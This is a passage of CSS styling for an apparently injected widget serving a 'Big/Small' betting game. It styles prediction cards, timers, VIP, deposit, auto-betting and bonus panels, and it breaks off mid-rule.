0%,100% { opacity:1; box-shadow:0 0 0 0 rgba(52,211,153,.5) } 50% { opacity:.6; box-shadow:0 0 0 4px rgba(52,211,153,0) } }.back-btn { width: 32px; height: 32px; border-radius: 10px; flex-shrink: 0; display: flex; align-items: center; justify-content: center; border: 1px solid var(--back-bdr); background: var(--back-bg); color: var(--back-col); cursor: pointer; padding: 0; font-family: var(--f); transition: all .18s;}.back-btn svg { width: 14px; height: 14px; stroke: currentColor; fill: none; stroke-width: 2.5; stroke-linecap: round; stroke-linejoin: round }.back-btn:hover { color: var(--back-col-h); border-color: var(--back-bdr-h); background: var(--pro-lt) }.pro-top { display: flex; align-items: center; gap: 10px; margin-bottom: 10px }.pro-gameinfo { flex: 1; min-width: 0; display: flex; flex-direction: column; gap: 2px }.pro-gameinfo-row { display: flex; align-items: center; gap: 7px }.pro-game-name { font-size: 13.5px; font-weight: 800; color: var(--t-title); letter-spacing: -.25px; white-space: nowrap; overflow: hidden; text-overflow: ellipsis }:host(.light) .pro-game-name { color: #1f1f2e }.pro-live-badge { display: inline-flex; align-items: center; gap: 4px; background: rgba(52,211,153,.1); border: 1px solid rgba(52,211,153,.22); border-radius: 50px; padding: 2px 8px; font-size: 8px; font-weight: 800; text-transform: uppercase; letter-spacing: .8px; color: #34d399; flex-shrink: 0; white-space: nowrap }:host(.light) .pro-live-badge { background: rgba(22,163,74,.07); border-color: rgba(22,163,74,.2); color: #16a34a }.pro-round { font-size: 10px; font-weight: 600; color: var(--t-dim); letter-spacing: .4px; font-variant-numeric: tabular-nums; font-family: var(--f) }:host(.light) .pro-round { color: #9ca3af }.live-pip { width: 5px; height: 5px; border-radius: 50%; flex-shrink: 0; background: currentColor; animation: livePulse 2s ease-in-out infinite }.pro-timer-wrap { position: relative; text-align: center; margin: 0 0 10px; padding: 9px 12px 11px; background: var(--tw-bg); border: 1px solid var(--tw-bdr); border-radius: 16px; overflow: hidden }.pro-timer-wrap::after { content: \'\'; position: absolute; bottom: 0; left: 0; height: 3px; border-radius: 0 3px 3px 0; width: var(--pct,100%); background: linear-gradient(90deg, var(--live), #a7f3d0); transition: width 1s linear, background .6s }.pro-timer-wrap.tw-warn::after { background: linear-gradient(90deg, #f59e0b, #fde68a) }.pro-timer-wrap.tw-end::after { background: linear-gradient(90deg, #ef4444, #fca5a5) }.pro-timer-label { font-size: 9px; font-weight: 800; text-transform: uppercase; letter-spacing: 1px; color: var(--t-dim); margin-bottom: 2px }.pro-timer { font-size: 30px; font-weight: 900; letter-spacing: 2px; font-variant-numeric: tabular-nums; line-height: 1; color: var(--t-title); font-family: var(--f); transition: color .4s }.pro-timer.t-warn { color: #f59e0b }.pro-timer.t-end { color: #ef4444; animation: timerShake .45s var(--ease) infinite }@keyframes timerShake { 0%,100%{transform:scale(1)} 50%{transform:scale(1.07)} }.pro-card { background: var(--pc-bg); border: 1px solid var(--pc-bdr); border-radius: 16px; padding: 20px 14px 16px; box-shadow: var(--pc-shad); min-height: 138px; display: flex; align-items: center; justify-content: center; position: relative; overflow: hidden; transition: border-color .5s, box-shadow .5s;}.pro-card::before { content: \'\'; position: absolute; inset: 0; background: linear-gradient(105deg, transparent 35%, rgba(139,92,246,.05) 50%, transparent 65%); opacity: 0; transition: opacity .3s }.pro-card.shimmer::before { opacity: 1; animation: sweep 1.7s ease-in-out infinite }@keyframes sweep { 0%{transform:translateX(-100%)} 100%{transform:translateX(100%)} }.pro-card.c-big { border-color: rgba(254,170,87,.24); box-shadow: 0 10px 36px rgba(254,170,87,.12), 0 0 0 1px rgba(254,170,87,.1) }.pro-card.c-small { border-color: rgba(110,168,244,.24); box-shadow: 0 10px 36px rgba(110,168,244,.12), 0 0 0 1px rgba(110,168,244,.1) }:host(.light) .pro-card.c-big { border-color: rgba(254,170,87,.3); box-shadow: 0 6px 24px rgba(254,170,87,.15), 0 0 0 1px rgba(254,170,87,.12) }:host(.light) .pro-card.c-small { border-color: rgba(110,168,244,.3); box-shadow: 0 6px 24px rgba(110,168,244,.15), 0 0 0 1px rgba(110,168,244,.12) }.pro-scanning { display: flex; flex-direction: column; align-items: center; justify-content: center; gap: 14px; min-height: 100px; width: 100% }.scan-rings { position: relative; width: 52px; height: 52px }.scan-ring-o { position: absolute; inset: 0; border-radius: 50%; border: 2px solid transparent; border-top-color: var(--pro); animation: spin 1.3s linear infinite }.scan-ring-i { position: absolute; inset: 11px; border-radius: 50%; border: 2px solid transparent; border-top-color: var(--pro-txt); opacity: .5; animation: spin .75s linear infinite reverse }@keyframes spin { to { transform:rotate(360deg) } }.scan-label { font-size: 11px; font-weight: 600; color: var(--t-body); letter-spacing: .2px; font-family: var(--f); display: flex; align-items: center; gap: 3px }.s-dot { width:3px; height:3px; border-radius:50%; background:currentColor; opacity:.3; animation:blink 1.2s ease-in-out infinite }.s-dot:nth-child(2){animation-delay:.2s} .s-dot:nth-child(3){animation-delay:.4s}@keyframes blink { 0%,80%,100%{opacity:.2} 40%{opacity:.9} }.pro-prediction { width: 100%; text-align: center; animation: reveal .45s cubic-bezier(.2,.8,.2,1) }@keyframes reveal { from { opacity:0; transform:scale(.84); filter:blur(6px) } to { opacity:1; transform:scale(1); filter:blur(0) } }.streak-badge { display: none; align-items: center; justify-content: center; gap: 4px; padding: 3px 10px; border-radius: 50px; margin: 0 auto 10px; background: var(--pro-lt); color: var(--pro-txt); border: 1px solid rgba(139,92,246,.2); font-size: 9px; font-weight: 800; letter-spacing: .3px; text-transform: uppercase; width: fit-content }:host(.light) .streak-badge { background: rgba(224,60,60,.07); color: #b91c1c; border-color: rgba(224,60,60,.16) }.pred-hero { position: relative; display: flex; align-items: center; justify-content: center; margin-bottom: 12px; height: 68px }.pred-glow { position: absolute; width: 82px; height: 82px; border-radius: 50%; filter: blur(24px); opacity: 0; transition: opacity .5s, background .5s; pointer-events: none }.pred-glow.big { background: var(--big); opacity: .22 }.pred-glow.small { background: var(--small); opacity: .22 }:host(.light) .pred-glow.big { opacity: .16 }:host(.light) .pred-glow.small { opacity: .16 }.pred-ball { width: 60px; height: 60px; background-size: contain; background-repeat: no-repeat; background-position: center; filter: drop-shadow(0 6px 14px rgba(0,0,0,.25)); position: relative; z-index: 1; animation: float 3s ease-in-out infinite }@keyframes float { 0%,100%{transform:translateY(0)} 50%{transform:translateY(-4px)} }.pred-tags { display: flex; align-items: center; justify-content: center; gap: 8px; margin-bottom: 12px }.pred-size { padding: 7px 26px; border-radius: 50px; font-size: 15px; font-weight: 900; color: #fff; letter-spacing: -.1px; position: relative; overflow: hidden; transition: all .35s }.pred-size::after { content: \'\'; position: absolute; top: -60%; left: -40%; width: 180%; height: 160%; background: linear-gradient(135deg, rgba(255,255,255,.18), transparent 55%); pointer-events: none }.pred-size.big { background: linear-gradient(135deg,#FEAA57,#f97316); box-shadow:0 4px 18px rgba(254,170,87,.45) }.pred-size.small { background: linear-gradient(135deg,#6EA8F4,#3b82f6); box-shadow:0 4px 18px rgba(110,168,244,.45) }.pred-color { padding: 5px 14px; border-radius: 50px; font-size: 10px; font-weight: 800; color: #fff; letter-spacing: .4px; text-transform: uppercase }.pred-color.red { background: linear-gradient(135deg,#fb5b5b,#dc2626) }.pred-color.green { background: linear-gradient(135deg,#18b660,#16a34a) }.pred-color.violet { background: linear-gradient(135deg,#c86eff,#9333ea) }.pred-conf { display: flex; align-items: center; gap: 8px }.conf-track { flex: 1; height: 5px; background: var(--strip); border-radius: 3px; overflow: hidden }.conf-fill { height: 100%; border-radius: 3px; background: linear-gradient(90deg, var(--big), #fb5b5b); transition: width .7s var(--ease); width: 0; position: relative }.conf-fill.small { background: linear-gradient(90deg, var(--small), #6EA8F4) }.conf-fill::after { content: \'\'; position: absolute; right: -1px; top: -2px; bottom: -2px; width: 7px; background: inherit; border-radius: 50%; filter: blur(3px); opacity: .65 }.conf-pct { font-size: 12px; font-weight: 900; color: var(--t-title); font-variant-numeric: tabular-nums; min-width: 35px; text-align: right }:host(.light) .conf-pct { color: #1f1f2e }.pred-history { display: none; align-items: center; justify-content: center; gap: 4px; margin-top: 10px; padding-top: 10px; border-top: 1px solid var(--strip) }.hist-label { font-size: 9px; font-weight: 700; color: var(--t-dim); letter-spacing: .2px; margin-right: 2px }.hist-dot { width: 10px; height: 10px; border-radius: 50%; flex-shrink: 0; transition: transform .2s; cursor: default }.hist-dot.big { background: var(--big); box-shadow:0 0 5px rgba(254,170,87,.4) }.hist-dot.small { background: var(--small); box-shadow:0 0 5px rgba(110,168,244,.4) }.hist-dot:hover { transform: scale(1.4) }.vip-header { display: flex; align-items: center; gap: 9px; margin-bottom: 12px }.vip-header-label { flex: 1; font-size: 13.5px; font-weight: 800; color: var(--t-title); letter-spacing: -.2px }.vip-invite-pill { display: inline-flex; align-items: center; gap: 4px; background: var(--vip-lt); border: 1px solid var(--vip-bdr-h); border-radius: 50px; padding: 2px 8px; font-size: 8px; font-weight: 800; text-transform: uppercase; letter-spacing: .8px; color: var(--vip); white-space: nowrap }.vip-hero-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 18px; padding: 22px 16px 20px; text-align: center; margin-bottom: 10px; position: relative; overflow: hidden }.vip-hero-card::before { content: \'\'; position: absolute; top: -50px; left: 50%; transform: translateX(-50%); width: 140px; height: 140px; background: radial-gradient(circle, rgba(42,171,238,.13) 0%, transparent 70%); pointer-events: none }.vip-tg-ring { width: 60px; height: 60px; border-radius: 50%; background: linear-gradient(135deg, #2AABEE, #229ED9); display: flex; align-items: center; justify-content: center; margin: 0 auto 13px; box-shadow: 0 0 0 8px rgba(42,171,238,.1), 0 0 0 16px rgba(42,171,238,.05), 0 6px 24px rgba(42,171,238,.38); animation: tgPulse 2.8s ease-in-out infinite }@keyframes tgPulse { 0%,100% { box-shadow: 0 0 0 8px rgba(42,171,238,.1), 0 0 0 16px rgba(42,171,238,.05), 0 6px 24px rgba(42,171,238,.38) } 50% { box-shadow: 0 0 0 11px rgba(42,171,238,.14), 0 0 0 20px rgba(42,171,238,.06), 0 8px 30px rgba(42,171,238,.44) } }.vip-title { font-size: 17px; font-weight: 900; color: var(--gate-title); margin: 0 0 7px; letter-spacing: -.5px; font-family: var(--f); line-height: 1.2 }.vip-pitch { font-size: 11.5px; line-height: 1.6; color: var(--t-body); margin: 0; font-family: var(--f) }.vip-stats { display: grid; grid-template-columns: 1fr 1fr 1fr; margin: 0 0 10px; text-align: center; background: var(--stat-bg); border-radius: 14px; border: 1px solid var(--stat-bdr); padding: 10px 0 }.vip-stat { display: flex; flex-direction: column; gap: 1px }.vip-stat + .vip-stat { border-left: 1px solid var(--stat-bdr) }.stat-val { font-size: 17px; font-weight: 900; color: var(--gate-title); letter-spacing: -.5px; font-family: var(--f) }.stat-lbl { font-size: 9px; font-weight: 700; color: var(--t-dim); text-transform: uppercase; letter-spacing: .7px }.vip-cta { width: 100%; padding: 12px 16px; border-radius: 13px; border: none; background: linear-gradient(135deg, #2AABEE, #1a90cc); color: #fff; font-size: 13.5px; font-weight: 800; letter-spacing: .02px; cursor: pointer; display: flex; align-items: center; justify-content: center; gap: 7px; font-family: var(--f); box-shadow: 0 5px 20px rgba(42,171,238,.38), 0 0 0 1px rgba(42,171,238,.2); transition: all .2s var(--ease); position: relative; overflow: hidden }.vip-cta::after { content: \'\'; position: absolute; inset: 0; background: linear-gradient(135deg, rgba(255,255,255,.15), transparent 55%); pointer-events: none }.vip-cta:hover { box-shadow: 0 8px 28px rgba(42,171,238,.52), 0 0 0 1px rgba(42,171,238,.3); transform: translateY(-2px) }.vip-cta:active { transform: scale(.97); transition-duration: .08s }.vip-arrow { flex-shrink: 0; transition: transform .2s var(--ease) }.vip-cta:hover .vip-arrow { transform: translateX(3px) }.vip-note { text-align: center; font-size: 9.5px; color: var(--t-dim); margin: 8px 0 0; font-family: var(--f); font-weight: 500; letter-spacing: .1px }.gate-view { display: none; padding: 22px 16px 24px; text-align: center; animation: fadeUp .25s var(--ease) }.gate-icon { width: 46px; height: 46px; margin: 0 auto 12px; background: var(--pro-lt); border-radius: 50%; display: flex; align-items: center; justify-content: center; color: var(--pro); box-shadow: 0 0 0 6px var(--pro-glow) }.gate-title { font-size: 16px; font-weight: 900; color: var(--gate-title); margin: 0 0 6px; letter-spacing: -.4px; font-family: var(--f) }.gate-bal-wrap { margin-bottom: 10px }.gate-balance { display: inline-flex; align-items: center; background: var(--gate-bal-bg); padding: 5px 14px; border-radius: 50px; font-size: 13px; font-weight: 800; color: var(--gate-bal-col); border: 1px solid var(--gate-bal-bdr); font-family: var(--f) }.gate-desc { font-size: 11px; line-height: 1.55; color: var(--t-body); margin: 0 0 16px; font-family: var(--f) }.gate-actions { display: flex; flex-direction: column; gap: 7px }.gate-btn { padding: 11px 14px; border-radius: 12px; border: none; font-size: 13px; font-weight: 700; cursor: pointer; display: flex; align-items: center; justify-content: center; font-family: var(--f); transition: all .2s var(--ease); position: relative; overflow: hidden }.gate-btn:active { transform: scale(.97) }.gate-btn::after { content: \'\'; position: absolute; inset: 0; background: linear-gradient(135deg, rgba(255,255,255,.12), transparent 55%); pointer-events: none }.btn-deposit { background: linear-gradient(135deg, #22c55e, #16a34a); color: #fff; box-shadow: 0 4px 16px rgba(34,197,94,.32) }.btn-deposit:hover { box-shadow: 0 6px 22px rgba(34,197,94,.44); transform: translateY(-1px) }.btn-telegram { background: var(--card-bg); color: var(--t-body); border: 1px solid var(--card-bdr); font-weight: 600; font-size: 12px }.btn-telegram:hover { color: var(--t-title); border-color: var(--pro-bdr-h) }.pro-prediction .pred-hero, .pro-prediction .pred-color { display: none }.pro-prediction.vip-mode .pred-hero { display: flex }.pro-prediction.vip-mode .pred-color { display: inline-block }.mine-header { display: flex; align-items: center; gap: 9px; margin-bottom: 12px }.mine-header-label { flex: 1; font-size: 13.5px; font-weight: 800; color: var(--t-title); letter-spacing: -.2px }.mine-energy-pill { display: inline-flex; align-items: center; gap: 4px; background: var(--mine-lt); border: 1px solid var(--mine-bdr-h); border-radius: 50px; padding: 2.5px 9px 2.5px 7px; font-size: 9px; font-weight: 700; letter-spacing: .5px; color: var(--mine); white-space: nowrap; animation: energyPulse 2.5s ease-in-out infinite }:host(.light) .mine-energy-pill { color: var(--mine-txt) }@keyframes energyPulse { 0%,100% { box-shadow: 0 0 0 0 transparent } 50% { box-shadow: 0 0 0 4px var(--mine-glow) } }.energy-svg { width: 11px; height: 11px; fill: currentColor; }/* ── Auto Mining ── */.view-mining { position: relative; }.view-mining.active { animation: vipFadeIn .16s cubic-bezier(.16, 1, .3, 1) both; }.mine-shell { display: flex; flex-direction: column; }.mine-card { background: var(--card-bg); border: 1px solid var(--card-bdr); border-radius: 14px; overflow: hidden; position: relative;}.mine-card::before { content: \'\'; position: absolute; top: -1px; left: 14px; right: 14px; height: 1px; background: linear-gradient(90deg, transparent, color-mix(in srgb, var(--mine) 32%, transparent), transparent); pointer-events: none;}.mine-row { display: flex; align-items: center; justify-content: space-between; gap: 8px; padding: 9px 13px; min-height: 36px; border-bottom: 1px solid var(--strip);}.mine-lbl { font-size: 11.5px; font-weight: 600; color: var(--t-body); letter-spacing: -.05px; display: inline-flex; align-items: center; gap: 6px; flex-shrink: 0;}.mine-lbl-icon { width: 14px; height: 14px; flex-shrink: 0; opacity: .6; }.mine-val { font-size: 13px; font-weight: 800; color: var(--mine); font-family: var(--f); font-variant-numeric: tabular-nums; letter-spacing: -.2px;}.mine-input-wrap { display: flex; align-items: center; gap: 3px; background: var(--back-bg); border: 1px solid var(--card-bdr); border-radius: 8px; padding: 4px 8px; transition: border-color .15s, box-shadow .15s;}.mine-input-wrap:focus-within { border-color: var(--mine-bdr-h); box-shadow: 0 0 0 3px var(--mine-glow);}.mine-symbol { font-size: 10px; font-weight: 600; color: var(--t-dim); }.mine-input { width: 68px; background: transparent; border: none; outline: none; padding: 0; font-size: 12px; font-weight: 700; color: var(--t-title); font-family: var(--f); text-align: right; -webkit-appearance: none; appearance: none; font-variant-numeric: tabular-nums;}.mine-input::-webkit-inner-spin-button, .mine-input::-webkit-outer-spin-button { -webkit-appearance: none; margin: 0 }.mine-terminal-section { padding: 9px 11px; border-bottom: 1px solid var(--strip);}.mining-terminal { background: var(--back-bg); border: 1px solid var(--card-bdr); border-radius: 9px; padding: 8px 10px; height: 72px; overflow-y: auto; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 9px; color: var(--t-dim); display: flex; flex-direction: column; gap: 2px; scrollbar-width: none; scroll-behavior: smooth;}.mining-terminal::-webkit-scrollbar { display: none }.mining-terminal .console-line.win { color: var(--mine); }.mining-terminal .console-line.loss { color: var(--pro); }.mining-terminal .console-line.wait { color: var(--t-dim); }.mining-terminal .console-line.active { color: var(--mine); font-weight: 600; }.mine-card-foot { padding: 10px 13px 11px; }.mine-cta { width: 100%; padding: 11px; border-radius: 11px; border: none; background: var(--mine); color: #fff; font-size: 12.5px; font-weight: 700; letter-spacing: -.1px; cursor: pointer; font-family: var(--f); box-shadow: 0 2px 12px color-mix(in srgb, var(--mine) 30%, transparent); transition: transform .15s cubic-bezier(.16, 1, .3, 1), box-shadow .15s cubic-bezier(.16, 1, .3, 1), background .15s; position: relative; overflow: hidden;}.mine-cta::after { content: \'\'; position: absolute; inset: 0; background: linear-gradient(135deg, rgba(255, 255, 255, .1), transparent 52%); pointer-events: none;}.mine-cta:hover { box-shadow: 0 4px 16px color-mix(in srgb, var(--mine) 40%, transparent); }.mine-cta:active { transform: scale(.98); transition-duration: .06s; }.mine-cta.active { background: var(--pro); box-shadow: 0 2px 12px color-mix(in srgb, var(--pro) 30%, transparent);}.mine-cta.active:hover { box-shadow: 0 4px 16px color-mix(in srgb, var(--pro) 40%, transparent); }.mine-note { text-align: center; font-size: 9.5px; color: var(--t-dim); margin: 7px 0 0; font-weight: 500; letter-spacing: .02px;}.mine-hist-btn { width: 32px; height: 32px; border-radius: 10px; flex-shrink: 0; margin-left: auto; display: flex; align-items: center; justify-content: center; border: 1px solid var(--mine-bdr-h); background: var(--mine-lt); color: var(--mine); cursor: pointer; padding: 0; transition: background .15s, color .15s, border-color .15s, transform .15s;}.mine-hist-btn svg { width: 14px; height: 14px; }.mine-hist-btn:hover { background: var(--mine); color: #fff; }.mine-hist-btn:active { transform: scale(.97); transition-duration: .06s; }.mining-energy-modal { position: absolute; inset: 0; z-index: 100; background: rgba(10, 8, 28, 0.88); backdrop-filter: blur(12px); -webkit-backdrop-filter: blur(12px); display: flex; align-items: center; justify-content: center; border-radius: 16px; padding: 20px; box-sizing: border-box; animation: modalPop .2s cubic-bezier(.16, 1, .3, 1) forwards;}@keyframes modalPop { 0% { opacity: 0; transform: scale(.97); } 100% { opacity: 1; transform: scale(1); } }.energy-modal-close { position: absolute; top: 10px; right: 10px; width: 28px; height: 28px; border-radius: 50%; background: var(--back-bg); border: 1px solid var(--card-bdr); display: flex; align-items: center; justify-content: center; cursor: pointer; transition: background .15s; padding: 0;}.energy-modal-close svg { width: 14px; height: 14px; color: var(--t-dim); }.energy-modal-close:hover { background: var(--strip); }.energy-modal-content { text-align: center; max-width: 220px; display: flex; flex-direction: column; align-items: center; gap: 8px;}.energy-modal-icon { width: 50px; height: 50px; border-radius: 14px; background: var(--pro-lt); border: 1px solid var(--pro-bdr-h); display: flex; align-items: center; justify-content: center; color: var(--pro);}.energy-modal-icon svg { width: 28px; height: 28px; }.energy-modal-title { font-size: 14px; font-weight: 800; color: var(--t-title); letter-spacing: -.2px; }.energy-modal-desc { font-size: 10.5px; font-weight: 500; color: var(--t-body); line-height: 1.5; }.energy-modal-actions { display: flex; flex-direction: column; gap: 7px; width: 100%; margin-top: 6px; }.energy-btn-primary { width: 100%; padding: 11px; border-radius: 11px; font-size: 12.5px; font-weight: 700; cursor: pointer; font-family: var(--f); border: none; background: var(--mine); color: #fff; box-shadow: 0 2px 12px color-mix(in srgb, var(--mine) 28%, transparent); transition: transform .15s, box-shadow .15s;}.energy-btn-primary:hover { box-shadow: 0 4px 16px color-mix(in srgb, var(--mine) 38%, transparent); }.energy-btn-primary:active { transform: scale(.98); }.energy-btn-secondary { width: 100%; padding: 10px; border-radius: 11px; font-size: 11.5px; font-weight: 600; cursor: pointer; font-family: var(--f); background: transparent; color: var(--t-body); border: 1px solid var(--card-bdr); transition: border-color .15s, transform .15s;}.energy-btn-secondary:hover { border-color: var(--pro-bdr-h); color: var(--t-title); }.energy-btn-secondary:active { transform: scale(.98); }:host(.light) .mining-energy-modal { background: rgba(255, 255, 255, 0.94); }.console-line { line-height: 1.4; animation: consoleFade .2s cubic-bezier(.16, 1, .3, 1) both; letter-spacing: .1px; }@keyframes consoleFade { from { opacity: 0; transform: translateY(3px); } to { opacity: 1; transform: translateY(0); } }.mining-history-modal { position: absolute; inset: 0; z-index: 100; background: rgba(10, 8, 28, 0.88); backdrop-filter: blur(12px); -webkit-backdrop-filter: blur(12px); display: flex; flex-direction: column; border-radius: 16px; padding: 12px; box-sizing: border-box; animation: modalPop .2s cubic-bezier(.16, 1, .3, 1) forwards;}.history-modal-content { flex: 1; display: flex; flex-direction: column; gap: 7px; overflow: hidden; padding-top: 18px; }.history-modal-title { font-size: 13px; font-weight: 800; color: var(--t-title); letter-spacing: -.15px; text-align: center; }.history-list { flex: 1; overflow-y: auto; display: flex; flex-direction: column; gap: 3px; scrollbar-width: none; padding: 2px 0; }.history-list::-webkit-scrollbar { display: none; }.history-list:empty::after { content: \'No mining history yet.\'; display: block; text-align: center; font-size: 10px; color: var(--t-dim); padding: 28px 0; }.hist-entry { display: flex; align-items: center; gap: 7px; padding: 7px 9px; border-radius: 8px; background: var(--back-bg); border: 1px solid var(--card-bdr); font-size: 9.5px; animation: consoleFade .18s ease both;}.hist-entry .hist-side { font-weight: 800; text-transform: uppercase; letter-spacing: .3px; font-size: 8.5px; min-width: 28px; }.hist-entry .hist-side.BigSmall_Big { color: var(--big); }.hist-entry .hist-side.BigSmall_Small { color: var(--small); }.hist-entry .hist-amt { flex: 1; color: var(--t-body); font-variant-numeric: tabular-nums; }.hist-entry .hist-net { font-weight: 800; font-variant-numeric: tabular-nums; min-width: 48px; text-align: right; }.hist-entry .hist-net.win { color: var(--mine); }.hist-entry .hist-net.loss { color: var(--pro); }.hist-entry .hist-time { font-size: 8px; color: var(--t-dim); min-width: 44px; text-align: right; }.history-clear-btn { width: 100%; padding: 9px; border-radius: 9px; border: 1px solid var(--card-bdr); background: transparent; color: var(--t-dim); font-size: 10px; font-weight: 600; cursor: pointer; font-family: var(--f); transition: border-color .15s, color .15s, transform .15s; flex-shrink: 0;}.history-clear-btn:hover { border-color: var(--pro-bdr-h); color: var(--pro); }.history-clear-btn:active { transform: scale(.98); }:host(.light) .mining-history-modal { background: rgba(255, 255, 255, 0.94); }@media (min-width: 768px) { .panel { width: min(90vw, 310px) } .menu-home-opt { padding: 12px 13px } .menu-home-name { font-size: 13.5px } }@media (max-width: 320px) { .panel { width: 94vw } .pro-timer { font-size: 24px } .pred-ball { width: 48px; height: 48px } .pred-size { padding: 6px 18px; font-size: 13px } .pro-card { padding: 14px 10px; min-height: 112px } .pred-hero { height: 56px } .mine-input { width: 55px; font-size: 11px } .mine-cta { padding: 10px; font-size: 12px } .mining-terminal { height: 64px } }.wg-overlay { position: fixed; top: 0; left: var(--bv-left, 0px); width: var(--bv-width, 100%); height: 100%; background: rgba(0,0,0,0.75); z-index: 2005 }.wg-overlay.inactive { display: none }.wg-popup { position: fixed; top: 50%; left: calc(var(--bv-left, 0px) + var(--bv-width, 100%) / 2); transform: translate(-50%, -50%); z-index: 2006; width: min(300px, calc(var(--bv-width, 100%) - 32px)); background: #1e1e3a; border-radius: 18px; overflow: hidden; display: flex; flex-direction: column; box-shadow: 0 8px 40px rgba(0,0,0,0.6) }.wg-popup.inactive { display: none }:host(.light) .wg-popup { background: #fff }.wg-close-x { position: absolute; top: 10px; right: 12px; width: 26px; height: 26px; border-radius: 50%; background: rgba(255,255,255,0.1); display: flex; align-items: center; justify-content: center; font-size: 12px; color: rgba(255,255,255,0.7); cursor: pointer; z-index: 1 }:host(.light) .wg-close-x { background: rgba(0,0,0,0.07); color: #666 }.wg-pop-hero { text-align: center; padding: 28px 20px 14px; background: #1e1e3a }:host(.light) .wg-pop-hero { background: #fff }.wg-pop-icon { font-size: 44px; line-height: 1; margin-bottom: 10px }.wg-pop-amount { font-size: 28px; font-weight: 900; color: #fff; letter-spacing: -0.5px; margin-bottom: 8px }:host(.light) .wg-pop-amount { color: #111 }.wg-pop-pill { display: inline-block; padding: 4px 12px; border-radius: 99px; background: rgba(245,180,0,0.15); border: 1px solid rgba(245,180,0,0.35); font-size: 10.5px; font-weight: 600; color: #f5c842; letter-spacing: .2px }:host(.light) .wg-pop-pill { background: rgba(249,89,89,0.08); border-color: rgba(249,89,89,0.25); color: #f95959 }.wg-pop-stats { display: flex; gap: 6px; padding: 0 16px 12px; justify-content: center }.wg-stat-chip { flex: 1; text-align: center; padding: 7px 4px; border-radius: 10px; background: rgba(255,255,255,0.06); border: 1px solid rgba(255,255,255,0.1); font-size: 10px; font-weight: 600; color: #c8cad0 }:host(.light) .wg-stat-chip { background: #f5f5ff; border-color: #e0e0f0; color: #555 }.wg-pop-body { padding: 0 16px 14px; font-size: 11.5px; color: #7b7e9a; line-height: 1.65; text-align: center }:host(.light) .wg-pop-body { color: #777 }.wg-pop-cta { display: block; width: calc(100% - 32px); margin: 0 16px 10px; padding: 14px; border-radius: 12px; border: none; background: linear-gradient(90deg, #f5a623 0%, #f5c842 100%); color: #1a1200; font-size: 15px; font-weight: 800; cursor: pointer; font-family: inherit; letter-spacing: .1px }:host(.light) .wg-pop-cta { background: linear-gradient(90deg, #f95959 0%, #ff8c6e 100%); color: #fff }.wg-pop-cta:active { opacity: .9 }.wg-pop-footer { display: flex; align-items: center; gap: 7px; padding: 8px 16px 16px; justify-content: center }.wg-checkbox { width: 17px; height: 17px; border-radius: 50%; border: 1.5px solid #4a4d6a; display: flex; align-items: center; justify-content: center; cursor: pointer; flex-shrink: 0; transition: background .15s, border-color .15s }.wg-checkbox.checked { background: #07c160; border-color: #07c160 }.wg-check-tick { font-size: 10px; color: #fff; opacity: 0; transition: opacity .15s }.wg-checkbox.checked .wg-check-tick { opacity: 1 }.wg-no-remind { font-size: 11px; color: #4a4d6a; cursor: pointer }:host(.light) .wg-no-remind { color: #aaa }.bonus-view { position: fixed; top: 0; left: var(--bv-left, 0px); width: var(--bv-width, 100%); height: 100%; z-index: 9999; display: none; flex-direction: column; background: #1a1a2c; font-family: -apple-system, "system-ui", "Helvetica Neue", Helvetica, "Segoe UI", Arial, Roboto, sans-serif; color: #c8cad0 }:host(.light) .bonus-view { background: #f7f8ff; color: #333 }.bonus-hdr { display: flex; align-items: center; gap: 0; padding: 0 16px; height: 49px; background: #22224b; flex-shrink: 0 }:host(.light) .bonus-hdr { background: linear-gradient(90deg, #f95959 0%, #ff9a8e 100%) }.bonus-back-btn { background: none; border: none; padding: 0; margin-right: 8px; cursor: pointer; color: #fff; display: flex; align-items: center; justify-content: center; width: 32px; height: 32px }.bonus-back-btn svg { width: 20px; height: 20px; fill: none; stroke: currentColor; stroke-width: 2; stroke-linecap: round; stroke-linejoin: round }.bonus-ttl { font-size: 19px; font-weight: 400; color: #fff; flex: 1; text-align: center; margin-right: 32px }.bonus-scroll { flex: 1; overflow-y: auto; -webkit-overflow-scrolling: touch }.bonus-hero { padding: 24px 20px 16px; text-align: center }.bonus-hero-icon { font-size: 32px; margin-bottom: 6px }.bonus-h2 { font-size: 18px; font-weight: 700; color: #e8e9f0; margin: 0 0 5px; line-height: 1.2 }:host(.light) .bonus-h2 { color: #1a1a1a }.bonus-sub { font-size: 12px; color: #8b8ea0; line-height: 1.5; margin: 0 auto; max-width: 240px }:host(.light) .bonus-sub { color: #666 }.bonus-stats-row { display: flex; gap: 6px; padding: 0 14px; margin-bottom: 10px }.bonus-stat { flex: 1; text-align: center; background: #22224b; border: 1px solid #2d3060; border-radius: 10px; padding: 10px 4px }:host(.light) .bonus-stat { background: #fff; border-color: #e8e8e8 }.bonus-stat-val { display: block; font-size: 15px; font-weight: 700; color: #f5c842; letter-spacing: -.2px }:host(.light) .bonus-stat-val { color: #d97706 }.bonus-stat-lbl { display: block; font-size: 9px; font-weight: 600; color: #5a5d72; text-transform: uppercase; letter-spacing: .3px; margin-top: 2px }:host(.light) .bonus-stat-lbl { color: #999 }.bonus-prog-card { margin: 0 14px 10px; background: #22224b; border: 1px solid #2d3060; border-radius: 10px; padding: 11px 12px }:host(.light) .bonus-prog-card { background: #fff; border-color: #e8e8e8 }.bonus-prog-lbl { display: flex; justify-content: space-between; align-items: center; font-size: 10px; font-weight: 600; color: #5a5d72; text-transform: uppercase; letter-spacing: .3px; margin-bottom: 7px }:host(.light) .bonus-prog-lbl { color: #999 }.bonus-prog-count { color: #f5c842; font-weight: 700 }:host(.light) .bonus-prog-count { color: #d97706 }.bonus-bar { height: 6px; border-radius: 99px; background: #2d3060; overflow: hidden }:host(.light) .bonus-bar { background: #eee }.bonus-bar-fill { height: 100%; width: 0%; border-radius: 99px; background: #f5c842; transition: width .4s ease }:host(.light) .bonus-bar-fill { background: #f95959 }.bonus-section-ttl { font-size: 10px; font-weight: 700; color: #5a5d72; text-transform: uppercase; letter-spacing: .5px; margin-bottom: 8px }:host(.light) .bonus-section-ttl { color: #bbb }.bonus-tiers { padding: 0 14px; margin-bottom: 14px }.bonus-tier { display: flex; align-items: center; gap: 10px; padding: 10px 12px; background: #22224b; border: 1px solid #2d3060; border-radius: 10px; margin-bottom: 5px }:host(.light) .bonus-tier { background: #fff; border-color: #e8e8e8 }.tier-badge { width: 26px; height: 26px; border-radius: 50%; display: flex; align-items: center; justify-content: center; font-size: 10px; font-weight: 700; color: 